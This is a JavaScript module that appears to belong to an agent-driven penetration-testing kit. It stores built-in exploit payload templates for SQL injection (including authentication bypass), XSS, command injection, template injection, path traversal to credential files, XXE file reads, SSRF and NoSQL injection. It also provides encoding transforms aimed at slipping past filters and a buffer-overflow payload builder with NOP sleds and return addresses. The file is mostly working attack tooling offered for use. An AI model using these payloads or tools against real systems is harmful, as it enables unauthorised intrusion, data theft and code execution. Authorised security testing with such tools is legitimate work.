/**
 * Exploit payload library and payload mutation engine.
 *
 * Every entry is a reusable text template or a binary buffer generator. The
 * library is editable from the agent tools and is stored under the DSH home
 * directory, never inside node_modules.
 */
import { closeSync, fsyncSync, lstatSync, openSync, readFileSync, renameSync, unlinkSync, writeFileSync } from 'node:fs'
import { randomBytes, randomUUID } from 'node:crypto'
import { join } from 'node:path'
import { assertNoLinkedDescendants } from '../../path-boundary.js'
import { kitSubdir } from './common.js'

const BUILTINS = [
  {
    id: 'sqli-boolean-true', name: 'SQLi boolean TRUE probe', category: 'sqli',
    description: 'Classic boolean-true comparison for numeric or quoted injection points.',
    template: "{{prefix}}' AND 1=1{{comment}}", variables: ['prefix', 'comment'], defaults: { prefix: '1', comment: '-- -' }, tags: ['web', 'boolean'],
  },
  {
    id: 'sqli-boolean-false', name: 'SQLi boolean FALSE probe', category: 'sqli',
    description: 'False counterpart paired with the TRUE probe for response differential testing.',
    template: "{{prefix}}' AND 1=2{{comment}}", variables: ['prefix', 'comment'], defaults: { prefix: '1', comment: '-- -' }, tags: ['web', 'boolean'],
  },
  {
    id: 'sqli-union-null', name: 'SQLi UNION NULL probe', category: 'sqli',
    description: 'Adjustable UNION SELECT NULL column-count probe.',
    template: "' UNION SELECT {{columns}}{{comment}}", variables: ['columns', 'comment'], defaults: { columns: 'NULL,NULL,NULL', comment: '-- -' }, tags: ['web', 'union'],
  },
  {
    id: 'sqli-time-mysql', name: 'SQLi time-based MySQL probe', category: 'sqli',
    description: 'Conditional sleep probe for MySQL/MariaDB; choose a delay and compare response time.',
    template: "' AND IF(1=1,SLEEP({{delay}}),0){{comment}}", variables: ['delay', 'comment'], defaults: { delay: '3', comment: '-- -' }, tags: ['web', 'blind', 'time'],
  },
  {
    id: 'sqli-time-mssql', name: 'SQLi time-based MSSQL probe', category: 'sqli',
    description: 'Stacked WAITFOR DELAY probe for Microsoft SQL Server.',
    template: "; WAITFOR DELAY '0:0:{{delay}}'{{comment}}", variables: ['delay', 'comment'], defaults: { delay: '3', comment: '--' }, tags: ['web', 'blind', 'time'],
  },
  {
    id: 'sqli-error-extractvalue', name: 'SQLi error-based extractvalue', category: 'sqli',
    description: 'MySQL extractvalue error probe that embeds a variable in the error message.',
    template: "' AND extractvalue(1,concat(0x7e,({{expr}}),0x7e)){{comment}}", variables: ['expr', 'comment'], defaults: { expr: '@@version', comment: '-- -' }, tags: ['web', 'error'],
  },
  {
    id: 'sqli-auth-bypass', name: 'SQLi OR authentication bypass', category: 'sqli',
    description: 'Authentication predicate probe for a quote-terminated username field.',
    template: "{{username}}' OR '1'='1'{{comment}}", variables: ['username', 'comment'], defaults: { username: 'admin', comment: '-- -' }, tags: ['web', 'auth'],
  },
  {
    id: 'xss-script', name: 'XSS script tag', category: 'xss',
    description: 'Reflected/stored script execution probe with a caller-controlled callback expression.',
    template: '<script>{{callback}}</script>', variables: ['callback'], defaults: { callback: 'alert(document.domain)' }, tags: ['web', 'html'],
  },
  {
    id: 'xss-img-error', name: 'XSS image onerror', category: 'xss',
    description: 'Attribute-breakout image error handler.',
    template: '"><img src=x onerror="{{callback}}">', variables: ['callback'], defaults: { callback: 'alert(document.domain)' }, tags: ['web', 'attribute'],
  },
  {
    id: 'xss-svg-onload', name: 'XSS SVG onload', category: 'xss',
    description: 'SVG onload vector with no script tag.',
    template: '"><svg onload="{{callback}}">', variables: ['callback'], defaults: { callback: 'alert(document.domain)' }, tags: ['web', 'svg'],
  },
  {
    id: 'xss-javascript-uri', name: 'XSS javascript: URI', category: 'xss',
    description: 'URI-scheme probe for href/src sinks.',
    template: 'javascript:{{callback}}//', variables: ['callback'], defaults: { callback: 'alert(document.domain)' }, tags: ['web', 'uri'],
  },
  {
    id: 'xss-polyglot', name: 'XSS context polyglot', category: 'xss',
    description: 'Multi-context polyglot with configurable callback.',
    template: `javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+{{callback}}//'>`, variables: ['callback'], defaults: { callback: 'alert(document.domain)' }, tags: ['web', 'polyglot'],
  },
  {
    id: 'cmdi-semicolon-unix', name: 'Command injection ; separator', category: 'command-injection',
    description: 'POSIX shell command chaining probe.',
    template: '; {{cmd}} ;#', variables: ['cmd'], defaults: { cmd: 'id' }, tags: ['shell', 'unix'],
  },
  {
    id: 'cmdi-subshell-unix', name: 'Command injection $() substitution', category: 'command-injection',
    description: 'POSIX command substitution inside an existing argument.',
    template: '$({{cmd}})', variables: ['cmd'], defaults: { cmd: 'id' }, tags: ['shell', 'unix'],
  },
  {
    id: 'cmdi-pipe-win', name: 'Command injection Windows pipe', category: 'command-injection',
    description: 'Windows cmd.exe pipeline probe.',
    template: '| {{cmd}}', variables: ['cmd'], defaults: { cmd: 'whoami' }, tags: ['shell', 'windows'],
  },
  {
    id: 'ssti-eval', name: 'SSTI arithmetic probe', category: 'ssti',
    description: 'Template-expression arithmetic probe; expected result is 49.',
    template: '{{7*7}}', variables: [], defaults: {}, tags: ['web', 'template'],
  },
  {
    id: 'ssti-mako', name: 'SSTI Mako expression probe', category: 'ssti',
    description: 'Mako-style server-side expression probe.',
    template: '${7*7}', variables: [], defaults: {}, tags: ['web', 'template'],
  },
  {
    id: 'traversal-unix', name: 'Path traversal POSIX', category: 'path-traversal',
    description: 'Adjustable-depth traversal to a target file.',
    template: '{{dots}}etc/passwd', variables: ['dots'], defaults: { dots: '../../../../../../../../' }, tags: ['web', 'lfi'],
  },
  {
    id: 'traversal-win', name: 'Path traversal Windows', category: 'path-traversal',
    description: 'Adjustable-depth traversal to the Windows hosts file.',
    template: '{{dots}}Windows/win.ini', variables: ['dots'], defaults: { dots: '..\\..\\..\\..\\..\\..\\..\\..\\' }, tags: ['web', 'lfi'],
  },
  {
    id: 'xxe-file-unix', name: 'XXE local file disclosure', category: 'xxe',
    description: 'External entity template for XML parsers that resolve local files.',
    template: '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///{{path}}">]><r>&x;</r>', variables: ['path'], defaults: { path: 'etc/passwd' }, tags: ['xml', 'file-read'],
  },
  {
    id: 'ssrf-url', name: 'SSRF URL probe', category: 'ssrf',
    description: 'URL value for server-side fetch sinks; pair with an out-of-band callback host when needed.',
    template: '{{url}}', variables: ['url'], defaults: { url: 'http://127.0.0.1:80/' }, tags: ['web', 'ssrf'],
  },
  {
    id: 'open-redirect', name: 'Open redirect probe', category: 'open-redirect',
    description: 'Common redirect-target forms; use a domain you control for verification.',
    template: '//{{host}}/%2f..', variables: ['host'], defaults: { host: 'example.org' }, tags: ['web', 'redirect'],
  },
  {
    id: 'format-string-leak', name: 'Format string pointer leak', category: 'format-string',
    description: 'Multiple positional pointer reads for a printf-style sink.',
    template: '{{spec}}', variables: ['spec'], defaults: { spec: '%1$p.%2$p.%3$p.%4$p.%5$p.%6$p.%7$p.%8$p' }, tags: ['native', 'memory'],
  },
  {
    id: 'buffer-overflow-cyclic', name: 'Buffer overflow cyclic marker', category: 'buffer-overflow',
    description: 'Marker template for crash-offset triage. Render with a pattern value, or use offense_payload_generate for binary output.',
    template: '{{pattern}}', variables: ['pattern'], defaults: {}, tags: ['native', 'memory'],
  },
  {
    id: 'nosqli-ne-json', name: 'NoSQL injection $ne predicate', category: 'nosqli',
    description: 'Mongo-style operator object for JSON parameter injection tests.',
    template: '{"$ne":null}', variables: [], defaults: {}, tags: ['web', 'nosql'],
  },
]

function emptyStore() {
  return { overrides: {}, custom: [], hidden: [] }
}

const LIBRARY_STATE_ERROR = 'Payload library is corrupt or unavailable; refusing to use or overwrite it.'
const LIBRARY_SAVE_ERROR = 'Payload library could not be saved.'
const UNSAFE_KEYS = new Set(['__proto__', 'constructor', 'prototype'])

function stateFailure(cause) {
  return new Error(LIBRARY_STATE_ERROR, cause === undefined ? undefined : { cause })
}

function isPlainObject(value) {
  if (value === null || typeof value !== 'object') return false
  const prototype = Object.getPrototypeOf(value)
  return prototype === Object.prototype || prototype === null
}

function hasUnsafeKey(object) {
  return Object.keys(object).some(key => UNSAFE_KEYS.has(key))
}

function validStoredLibrary(parsed) {
  if (!isPlainObject(parsed)) return false
  const overrides = Object.hasOwn(parsed, 'overrides') ? parsed.overrides : {}
  const custom = Object.hasOwn(parsed, 'custom') ? parsed.custom : []
  const hidden = Object.hasOwn(parsed, 'hidden') ? parsed.hidden : []
  if (!isPlainObject(overrides) || hasUnsafeKey(overrides)) return false
  if (!Object.keys(overrides).every(id => id.trim() !== '' && isPlainObject(overrides[id]) && !hasUnsafeKey(overrides[id]))) return false
  if (!Array.isArray(custom) || !custom.every(row => isPlainObject(row) && !hasUnsafeKey(row) && typeof row.id === 'string' && row.id.trim() !== '')) return false
  if (!Array.isArray(hidden) || !hidden.every(id => typeof id === 'string' && id.trim() !== '')) return false
  return true
}

function checkedLibraryFile() {
  try {
    const dir = kitSubdir('payloads')
    return assertNoLinkedDescendants(dir, join(dir, 'library.json'))
  } catch (error) {
    throw stateFailure(error)
  }
}

export function loadStore() {
  const file = checkedLibraryFile()
  let info
  try {
    info = lstatSync(file)
  } catch (error) {
    if (error.code === 'ENOENT') return emptyStore()
    throw stateFailure(error)
  }
  if (!info.isFile()) throw stateFailure()
  let parsed
  try {
    parsed = JSON.parse(readFileSync(file, 'utf8'))
  } catch (error) {
    throw stateFailure(error)
  }
  if (!validStoredLibrary(parsed)) throw stateFailure()
  return {
    overrides: Object.hasOwn(parsed, 'overrides') ? parsed.overrides : {},
    custom: Object.hasOwn(parsed, 'custom') ? parsed.custom : [],
    hidden: Object.hasOwn(parsed, 'hidden') ? parsed.hidden : [],
  }
}

function saveStore(store) {
  const file = checkedLibraryFile()
  const tmp = `${file}.${process.pid}.${randomUUID()}.tmp`
  let fd
  let staged = false
  try {
    fd = openSync(tmp, 'wx', 0o600)
    staged = true
    writeFileSync(fd, JSON.stringify(store, null, 2) + '\n', 'utf8')
    try { fsyncSync(fd) } catch (error) { if (error.code !== 'EINVAL' && error.code !== 'ENOTSUP') throw error }
    closeSync(fd)
    fd = undefined
    renameSync(tmp, file)
  } catch (error) {
    let cleanupError
    if (fd !== undefined) {
      try { closeSync(fd) } catch (closeError) { cleanupError = closeError }
    }
    if (staged) {
      try { unlinkSync(tmp) } catch (unlinkError) {
        if (unlinkError.code !== 'ENOENT' && cleanupError === undefined) cleanupError = unlinkError
      }
    }
    const failure = new Error(LIBRARY_SAVE_ERROR, { cause: error })
    if (cleanupError !== undefined) {
      Object.defineProperty(failure, 'cleanupError', { value: cleanupError, enumerable: false })
    }
    throw failure
  }
}

export function listPayloads({ category, search, include_hidden = false } = {}) {
  const store = loadStore()
  const hidden = new Set(store.hidden)
  const merged = new Map()
  for (const seed of BUILTINS) {
    const override = store.overrides[seed.id]
    merged.set(seed.id, { ...seed, ...(override || {}), builtin: true })
  }
  for (const row of store.custom) {
    if (!row || !row.id) continue
    merged.set(row.id, { ...row, builtin: false })
  }
  let rows = [...merged.values()]
  if (!include_hidden) rows = rows.filter(row => !hidden.has(row.id))
  const needle = String(search || '').trim().toLowerCase()
  rows = rows.filter(row => {
    if (category && row.category !== category) return false
    if (!needle) return true
    return [row.id, row.name, row.category, row.description, row.template, ...(row.tags || [])].join(' ').toLowerCase().includes(needle)
  })
  return rows.sort((a, b) => String(a.category).localeCompare(String(b.category)) || String(a.id).localeCompare(String(b.id)))
}

export function getPayload(id) {
  const key = String(id || '').trim()
  const row = listPayloads({ include_hidden: true }).find(item => item.id === key)
  if (!row) throw new Error(`Payload not found: ${id}`)
  return row
}

export function savePayload(input = {}) {
  const store = loadStore()
  const now = new Date().toISOString()
  const id = String(input.id || '').trim() || `${String(input.category || 'custom').toLowerCase().replace(/[^a-z0-9]+/g, '-')}-${randomBytes(3).toString('hex')}`
  const base = BUILTINS.find(row => row.id === id)
  const existing = store.custom.find(row => row.id === id)
  if (!base && !existing && !(input.name && input.template)) throw new Error('A new payload needs name and template')
  const row = {
    id,
    name: String(input.name ?? (existing || base || {}).name ?? id),
    category: String(input.category ?? (existing || base || {}).category ?? 'custom'),
    description: String(input.description ?? (existing || base || {}).description ?? ''),
    template: String(input.template ?? (existing || base || {}).template ?? ''),
    variables: Array.isArray(input.variables) ? input.variables.map(String) : ((existing || base || {}).variables || []),
    defaults: input.defaults && typeof input.defaults === 'object' ? input.defaults : ((existing || base || {}).defaults || {}),
    tags: Array.isArray(input.tags) ? input.tags.map(String) : ((existing || base || {}).tags || []),
    updated_at: now,
  }
  store.hidden = store.hidden.filter(x => x !== id)
  if (base) {
    store.overrides[id] = row
  } else {
    const idx = store.custom.findIndex(item => item.id === id)
    if (idx >= 0) store.custom[idx] = { ...store.custom[idx], ...row, created_at: store.custom[idx].created_at || now }
    else store.custom.push({ ...row, created_at: now })
  }
  saveStore(store)
  return getPayload(id)
}

export function deletePayload(id) {
  const store = loadStore()
  const key = String(id || '').trim()
  if (BUILTINS.some(row => row.id === key)) {
    if (!store.hidden.includes(key)) store.hidden.push(key)
    delete store.overrides[key]
  } else {
    store.custom = store.custom.filter(row => row.id !== key)
  }
  saveStore(store)
  return { ok: true, id: key, hidden: true }
}

export function renderTemplate(template, variables = {}, defaults = {}) {
  const values = { ...(defaults || {}), ...(variables || {}) }
  return String(template).replace(/\{\{\s*([A-Za-z_][A-Za-z0-9_.-]*)\s*\}\}/g, (whole, key) =>
    Object.prototype.hasOwnProperty.call(values, key) ? String(values[key]) : whole)
}

function hexToUtf8Escapes(s, prefix = '\\x') {
  return [...String(s)].map(ch => {
    const code = ch.codePointAt(0)
    if (code <= 0x7f && /[A-Za-z0-9]/.test(ch)) return ch
    if (code <= 0xff) return prefix + code.toString(16).padStart(2, '0')
    return [...Buffer.from(ch, 'utf8')].map(b => prefix + b.toString(16).padStart(2, '0')).join('')
  }).join('')
}

export const TRANSFORMS = {
  url: s => encodeURIComponent(s),
  url_double: s => encodeURIComponent(encodeURIComponent(s)),
  html: s => String(s).replace(/[&<>"']/g, ch => `&#x${ch.codePointAt(0).toString(16)};`),
  js_unicode: s => [...String(s)].map(ch => {
    const cp = ch.codePointAt(0)
    return cp <= 0xffff ? `\\u${cp.toString(16).padStart(4, '0')}` : `\\u{${cp.toString(16)}}`
  }).join(''),
  hex: s => Buffer.from(s, 'utf8').toString('hex'),
  hex_escaped: s => hexToUtf8Escapes(s, '\\x'),
  base64: s => Buffer.from(s, 'utf8').toString('base64'),
  upper: s => String(s).toUpperCase(),
  lower: s => String(s).toLowerCase(),
  alternate_case: s => [...String(s)].map((ch, i) => i % 2 ? ch.toUpperCase() : ch.toLowerCase()).join(''),
  reverse: s => [...String(s)].reverse().join(''),
  sql_ws: s => String(s).replace(/ /g, '/**/'),
  space_to_tab: s => String(s).replace(/ /g, '\t'),
  newline: s => String(s).replace(/ /g, '%0a'),
  crlf: s => String(s).replace(/ /g, '%0d%0a'),
  null_byte: s => String(s) + '\u0000',
  utf16le_hex: s => Buffer.from(s, 'utf16le').toString('hex'),
  overlong_slash: s => String(s).replace(/\//g, '%c0%af'),
  unicode_dots: s => String(s).replace(/\./g, '\uff0e'),
}

export function applyTransforms(value, transforms = []) {
  let out = String(value)
  const applied = []
  for (const raw of Array.isArray(transforms) ? transforms : [transforms]) {
    const name = String(raw).trim()
    if (!name) continue
    const fn = TRANSFORMS[name]
    if (!fn) throw new Error(`Unknown transform: ${name}. Available: ${Object.keys(TRANSFORMS).join(', ')}`)
    out = fn(out)
    applied.push(name)
  }
  return { value: out, applied }
}

export function renderPayload({ id, template, variables, transforms, label } = {}) {
  let row = null
  if (id) row = getPayload(id)
  const body = template !== undefined ? String(template) : row ? row.template : null
  if (body === null) throw new Error('Pass either id or template')
  const mergedVars = { ...(row && row.defaults ? row.defaults : {}), ...(variables || {}) }
  const rendered = renderTemplate(body, mergedVars, {})
  const mutated = applyTransforms(rendered, transforms)
  const buffer = Buffer.from(mutated.value, 'utf8')
  return {
    ok: true,
    id: row ? row.id : null,
    label: label || (row ? row.name : 'inline-template'),
    template: body,
    variables: mergedVars,
    transforms: mutated.applied,
    rendered: mutated.value,
    byte_length: buffer.length,
    hex: buffer.length <= 4096 ? buffer.toString('hex') : buffer.subarray(0, 4096).toString('hex') + '…',
    base64: buffer.length <= 8192 ? buffer.toString('base64') : undefined,
  }
}

export function combinePayloads({ parts = [], separator = '', transforms = [], variables = {} } = {}) {
  const encoded = []
  for (const part of Array.isArray(parts) ? parts : [parts]) {
    if (typeof part === 'string') {
      encoded.push({ source: 'inline', value: part })
      continue
    }
    if (!part || typeof part !== 'object') throw new Error('Each part must be an inline string or an object')
    const rendered = renderPayload({ ...part, variables: { ...(part.variables || {}), ...(variables || {}) } })
    encoded.push({ source: part.id || 'inline', value: rendered.rendered })
  }
  const joined = encoded.map(x => x.value).join(separator)
  const mutated = applyTransforms(joined, transforms)
  return {
    ok: true,
    parts: encoded,
    separator,
    transforms: mutated.applied,
    combined: mutated.value,
    byte_length: Buffer.byteLength(mutated.value, 'utf8'),
    hex: Buffer.from(mutated.value, 'utf8').toString('hex'),
  }
}

function deBruijnSequence(alphabet, order) {
  const k = alphabet.length
  const a = new Array(k * order).fill(0)
  const sequence = []
  const db = (t, p) => {
    if (t > order) {
      if (order % p === 0) for (let j = 1; j <= p; j++) sequence.push(a[j])
    } else {
      a[t] = a[t - p]
      db(t + 1, p)
      for (let j = a[t - p] + 1; j < k; j++) {
        a[t] = j
        db(t + 1, t)
      }
    }
  }
  db(1, 1)
  return sequence.map(i => alphabet[i])
}

const CYCLIC_ALPHABET = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'
let cyclicCache = null

export function cyclicSequence(order = 3) {
  const n = Number(order)
  if (!Number.isInteger(n) || n < 2 || n > 5) throw new Error('Cyclic order must be an integer from 2 to 5')
  if (n === 3) {
    if (!cyclicCache) cyclicCache = deBruijnSequence(CYCLIC_ALPHABET, 3).join('')
    return cyclicCache
  }
  return deBruijnSequence(CYCLIC_ALPHABET, n).join('')
}

export function findPatternOffset(value, pattern = 'cyclic') {
  const needle = String(value)
  if (!needle) throw new Error('value is required')
  if (pattern === 'cyclic') return cyclicSequence(3).indexOf(needle)
  const map = { A: 'A', nop: '\u0090', n: '\n' }
  if (Object.prototype.hasOwnProperty.call(map, pattern)) return needle === map[pattern].repeat(needle.length) ? 0 : -1
  return -1
}

function parseByteList(value) {
  if (value === undefined || value === null || value === '') return []
  if (Array.isArray(value)) return value.map(v => typeof v === 'string' ? parseInt(v.replace(/^0x/i, ''), 16) : Number(v)).filter(n => Number.isInteger(n) && n >= 0 && n <= 255)
  const text = String(value).trim()
  if (/^(?:[0-9a-fA-F]{2})+$/.test(text)) return [...Buffer.from(text, 'hex')]
  if (/^(?:0x[0-9a-fA-F]{1,2}[,;:\s]*)+$/.test(text)) return text.split(/[,;:\s]+/).filter(Boolean).map(v => parseInt(v, 16))
  return [...Buffer.from(text, 'latin1')]
}

function parseAddress(value, endian = 'little') {
  if (value === undefined || value === null || value === '') return Buffer.alloc(0)
  if (Buffer.isBuffer(value)) return value
  if (Array.isArray(value)) return Buffer.from(value)
  let text = String(value).trim().replace(/^0x/i, '').replace(/[\s:_-]/g, '')
  if (!/^[0-9a-fA-F]+$/.test(text) || text.length % 2) throw new Error(`Return address must be hex bytes: ${value}`)
  const buf = Buffer.from(text, 'hex')
  return endian === 'big' ? buf : Buffer.from(buf).reverse()
}

function filterBadBytes(buf, bad) {
  if (!bad.length) return { data: buf, removed: 0 }
  const set = new Set(bad)
  const kept = Buffer.from([...buf].filter(b => !set.has(b)))
  return { data: kept, removed: buf.length - kept.length }
}

export function generateBuffer(options = {}) {
  const length = Math.max(0, Math.floor(Number(options.length ?? 256)))
  const pattern = String(options.pattern || 'cyclic')
  const order = Number(options.order || 3)
  const bad = parseByteList(options.badchars)
  let filler
  if (pattern === 'cyclic') {
    const seq = cyclicSequence(order)
    filler = Buffer.from(seq.slice(0, length), 'latin1')
  } else if (pattern === 'nop' || pattern === 'nops') {
    filler = Buffer.alloc(length, 0x90)
  } else if (pattern === 'random') {
    filler = randomBytes(length)
  } else if (pattern === 'A' || pattern === 'B' || pattern === 'pattern') {
    const ch = pattern === 'B' ? 0x42 : 0x41
    filler = Buffer.alloc(length, ch)
  } else if (/^[0-9a-fA-F]{2}$/.test(pattern)) {
    filler = Buffer.alloc(length, parseInt(pattern, 16))
  } else if (pattern.length > 0) {
    filler = Buffer.from(pattern.repeat(Math.ceil(length / pattern.length)).slice(0, length), 'latin1')
  } else {
    filler = Buffer.alloc(0)
  }
  let removed = 0
  if (bad.length && (pattern === 'cyclic' || pattern === 'random' || pattern === 'nop')) {
    if (pattern === 'cyclic') {
      // Generate a longer sequence until the filtered filler reaches the requested length.
      let seq = cyclicSequence(order)
      let need = length
      let cursor = seq.length
      const chunks = []
      let current = filterBadBytes(filler, bad)
      removed += current.removed
      chunks.push(current.data)
      let have = current.data.length
      while (have < length) {
        const next = Buffer.from(seq.slice(0, Math.min(seq.length, need + bad.length * 4 + 64)), 'latin1')
        const filt = filterBadBytes(next, bad)
        removed += filt.removed
        chunks.push(filt.data)
        have += filt.data.length
        need = length - have
        cursor += 1
        if (cursor > 1000) break
      }
      filler = Buffer.concat(chunks).subarray(0, length)
    } else {
      const f = filterBadBytes(filler, bad)
      removed += f.removed
      filler = f.data
      // Pad with a safe byte when a bad char was removed.
      let pad = 0x41
      for (let candidate = 0x41; candidate <= 0x7e; candidate++) if (!bad.includes(candidate)) { pad = candidate; break }
      if (filler.length < length) filler = Buffer.concat([filler, Buffer.alloc(length - filler.length, pad)])
    }
  } else if (bad.length) {
    const f = filterBadBytes(filler, bad)
    removed += f.removed
    filler = f.data
  }
  // When offset is omitted, retain the complete generated filler. An explicit
  // offset trims the filler to that many bytes (typical exploit layout:
  // prefix + padding[offset] + return address + suffix).
  const offset = options.offset === undefined || options.offset === null
    ? filler.length
    : Math.max(0, Math.min(filler.length, Math.floor(Number(options.offset))))
  const body = Buffer.concat([Buffer.from(options.prefix || '', 'latin1'), filler.subarray(0, offset)])
  const ret = parseAddress(options.return_addr ?? options.returnAddress, options.endian || 'little')
  const suffix = Buffer.from(options.suffix || '', 'latin1')
  const payload = Buffer.concat([body, ret, suffix])
  const badSet = new Set(bad)
  const badHits = []
  for (let i = 0; i < payload.length; i++) if (badSet.has(payload[i])) badHits.push({ index: i, byte: payload[i] })
  return {
    ok: true,
    pattern,
    requested_filler_length: length,
    filler_length: filler.length,
    offset,
    return_address: ret.length ? '0x' + Buffer.from(ret).reverse().toString('hex').replace(/^0x/, '') : null,
    return_bytes_hex: ret.toString('hex'),
    total_length: payload.length,
    badchars_removed: removed,
    badchars_present_in_final: badHits.length,
    badchar_hits: badHits.slice(0, 100),
    hex: payload.length <= 65536 ? payload.toString('hex') : payload.subarray(0, 65536).toString('hex') + '…',
    base64: payload.length <= 65536 ? payload.toString('base64') : undefined,
  }
}

export { BUILTINS }
